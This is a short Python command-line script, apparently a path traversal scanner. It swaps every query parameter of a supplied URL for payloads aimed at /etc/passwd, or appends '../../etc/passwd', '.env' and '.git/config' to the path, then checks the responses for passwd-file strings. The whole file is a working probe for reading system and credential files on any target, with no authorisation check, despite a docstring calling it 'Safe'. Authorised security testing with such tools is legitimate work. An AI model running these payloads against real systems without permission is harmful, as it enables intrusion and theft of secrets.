from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse
import requests

# Traversal payloads to test
PAYLOADS = [
    "../etc/passwd",
    "../../etc/passwd",
    "../../../etc/passwd",
    "../../../../etc/passwd",
    "..%2f..%2fetc%2fpasswd",
    "..\\..\\etc\\passwd"
]

# Heuristics to detect /etc/passwd-like content
INDICATORS = ["root:", "/bin/", "nobody:", "daemon:"]

def test_traversal(url, timeout=8):
    """
    Test query parameters for path traversal vulnerabilities.
    Returns a dict with results per parameter.
    Safe: only sends harmless GET requests and looks for telltale strings.
    """
    parsed = urlparse(url)
    qs = dict(parse_qsl(parsed.query))
    results = {}

    # If no params, try to detect basic traversal via common file endpoints
    if not qs:
        results["note"] = "no_query_parameters"
        probes = {}
        for payload in ["../../etc/passwd", ".env", ".git/config"]:
            new_path = parsed.path.rstrip("/") + "/" + payload
            new_url = urlunparse(parsed._replace(path=new_path, query=""))
            try:
                r = requests.get(new_url, timeout=timeout, allow_redirects=True)
                body = r.text or ""
                found = any(ind in body for ind in INDICATORS)
                probes[payload] = {"status": r.status_code, "length": len(body), "indicator_found": found}
            except Exception as e:
                probes[payload] = {"error": str(e)}
        results["probes"] = probes
        return results

    for param in qs.keys():
        original_value = qs[param]
        results[param] = []
        for p in PAYLOADS:
            qs[param] = p
            new_q = urlencode(qs)
            new_url = urlunparse(parsed._replace(query=new_q))
            try:
                r = requests.get(new_url, timeout=timeout, allow_redirects=True)
                body = r.text or ""
                indicator_found = any(ind in body for ind in INDICATORS)
                results[param].append({
                    "payload": p,
                    "url": new_url,
                    "status": r.status_code,
                    "indicator_found": indicator_found
                })
            except Exception as e:
                results[param].append({"payload": p, "url": new_url, "error": str(e)})
        qs[param] = original_value

    return results

if __name__ == "__main__":
    import sys, json
    if len(sys.argv) < 2:
        print("Usage: python traversal.py <url-with-params>")
        sys.exit(1)
    url = sys.argv[1]
    out = test_traversal(url)
    print(json.dumps(out, indent=2))
